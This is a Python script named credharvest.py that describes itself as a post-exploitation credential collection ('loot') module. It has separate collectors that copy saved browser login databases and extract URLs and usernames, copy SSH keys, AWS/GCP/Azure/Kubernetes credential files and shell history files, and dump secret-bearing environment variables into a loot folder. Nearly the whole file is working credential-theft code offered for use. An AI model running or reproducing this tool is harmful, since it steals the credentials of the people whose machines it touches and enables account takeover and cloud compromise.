#!/usr/bin/env python3
"""
credharvest.py - YATIM CREDENTIAL COLLECTION
=================================================
Collects stored credentials from a host (post-exploitation loot module).

Modes:
  browser    - extract saved logins from Chrome/Edge/Firefox
  ssh        - collect SSH keys + known_hosts + config
  cloud      - collect AWS/GCP/Azure credential files
  env        - dump credential-bearing environment variables
  history    - shell history files
  all        - run every collector
  report     - list everything collected

Usage (local host):
  python credharvest.py all --out ./loot
  python credharvest.py browser --out ./loot

Note: read-only collection from the current user context.
"""

import argparse
import base64
import json
import os
import platform
import re
import shutil
import sqlite3
import sys
from datetime import datetime
from pathlib import Path

HOME = Path.home()
IS_WIN = platform.system() == "Windows"
IS_MAC = platform.system() == "Darwin"
IS_LINUX = platform.system() == "Linux"


def ensure(out):
    p = Path(out)
    p.mkdir(parents=True, exist_ok=True)
    return p


def browser_paths():
    paths = {}
    if IS_WIN:
        local = Path(os.environ.get("LOCALAPPDATA", ""))
        roaming = Path(os.environ.get("APPDATA", ""))
        paths["Chrome"] = local / "Google/Chrome/User Data/Default/Login Data"
        paths["Edge"] = local / "Microsoft/Edge/User Data/Default/Login Data"
        paths["Brave"] = local / "BraveSoftware/Brave-Browser/User Data/Default/Login Data"
        paths["Firefox"] = roaming / "Mozilla/Firefox/Profiles"
    elif IS_LINUX:
        paths["Chrome"] = HOME / ".config/google-chrome/Default/Login Data"
        paths["Chromium"] = HOME / ".config/chromium/Default/Login Data"
        paths["Firefox"] = HOME / ".mozilla/firefox"
    elif IS_MAC:
        paths["Chrome"] = HOME / "Library/Application Support/Google/Chrome/Default/Login Data"
        paths["Firefox"] = HOME / "Library/Application Support/Firefox/Profiles"
    return paths


def cmd_browser(out):
    o = ensure(out)
    found = []
    for name, p in browser_paths().items():
        if not p.exists():
            continue
        if p.is_dir():
            for prof in p.glob("*/logins.json"):
                try:
                    data = json.loads(prof.read_text())
                    found.append({"browser": name, "profile": str(prof),
                                  "logins": len(data.get("logins", []))})
                    shutil.copy(prof, o / f"{name}_logins.json")
                except Exception:
                    pass
        else:
            try:
                tmp = o / f"{name}_LoginData.db"
                shutil.copy(p, tmp)
                con = sqlite3.connect(tmp)
                rows = con.execute(
                    "SELECT origin_url,username_value,password_value FROM logins").fetchall()
                con.close()
                entries = [{"url": r[0], "user": r[1]} for r in rows]
                found.append({"browser": name, "path": str(p), "logins": len(entries)})
                (o / f"{name}_logins.txt").write_text(
                    "\n".join(f"{e['url']} | {e['user']}" for e in entries), encoding="utf-8")
            except Exception:
                pass
    report = {"ts": datetime.now().isoformat(), "browsers": found}
    (o / "browser_report.json").write_text(json.dumps(report, indent=2))
    for f in found:
        print(f"  [{f['browser']}] {f.get('logins')} saved logins")
    return found


def cmd_ssh(out):
    o = ensure(out)
    d = HOME / ".ssh"
    items = []
    if d.exists():
        for f in d.iterdir():
            if f.is_file():
                try:
                    shutil.copy(f, o / f"ssh_{f.name}")
                    items.append(f.name)
                except Exception:
                    pass
    print(f"  [ssh] {len(items)} files: {', '.join(items)}")
    return items


def cmd_cloud(out):
    o = ensure(out)
    found = []
    paths = [
        HOME / ".aws/credentials", HOME / ".aws/config",
        HOME / ".config/gcloud/credentials.db", HOME / ".config/gcloud/application_default_credentials.json",
        HOME / ".azure/accessTokens.json", HOME / ".azure/azureProfile.json",
        HOME / ".kube/config",
    ]
    for p in paths:
        if p.exists():
            try:
                shutil.copy(p, o / f"cloud_{p.parent.name}_{p.name}")
                found.append(str(p))
            except Exception:
                pass
    print(f"  [cloud] {len(found)} credential files")
    return found


def cmd_env(args):
    o = ensure(args.out)
    keys = ("AWS", "GCP", "AZURE", "TOKEN", "SECRET", "KEY", "PASSWORD", "PASS", "API")
    hits = {k: v for k, v in os.environ.items() if any(x in k.upper() for x in keys)}
    (o / "env_creds.json").write_text(json.dumps(hits, indent=2))
    print(f"  [env] {len(hits)} credential-bearing variables")
    return hits


def cmd_history(out):
    o = ensure(out)
    found = []
    for name in (".bash_history", ".zsh_history", ".python_history", ".mysql_history", ".psql_history"):
        p = HOME / name
        if p.exists():
            try:
                shutil.copy(p, o / f"hist_{name}")
                found.append(name)
            except Exception:
                pass
    print(f"  [history] {len(found)} files")
    return found


def main():
    ap = argparse.ArgumentParser(description="Credential collection module.")
    ap.add_argument("mode", choices=["browser", "ssh", "cloud", "env", "history", "all", "report"])
    ap.add_argument("--out", default="./_loot")
    args = ap.parse_args()

    print(f"[*] collect: {args.mode} -> {args.out}")
    if args.mode == "browser": cmd_browser(args.out)
    elif args.mode == "ssh": cmd_ssh(args.out)
    elif args.mode == "cloud": cmd_cloud(args.out)
    elif args.mode == "env": cmd_env(args)
    elif args.mode == "history": cmd_history(args.out)
    elif args.mode == "all":
        cmd_browser(args.out); cmd_ssh(args.out); cmd_cloud(args.out)
        cmd_env(args); cmd_history(args.out)
        print(f"[+] all collectors done -> {args.out}")
    elif args.mode == "report":
        o = ensure(args.out)
        for f in sorted(o.iterdir()):
            print(f"  {f.name}  ({f.stat().st_size}b)")


if __name__ == "__main__":
    main()
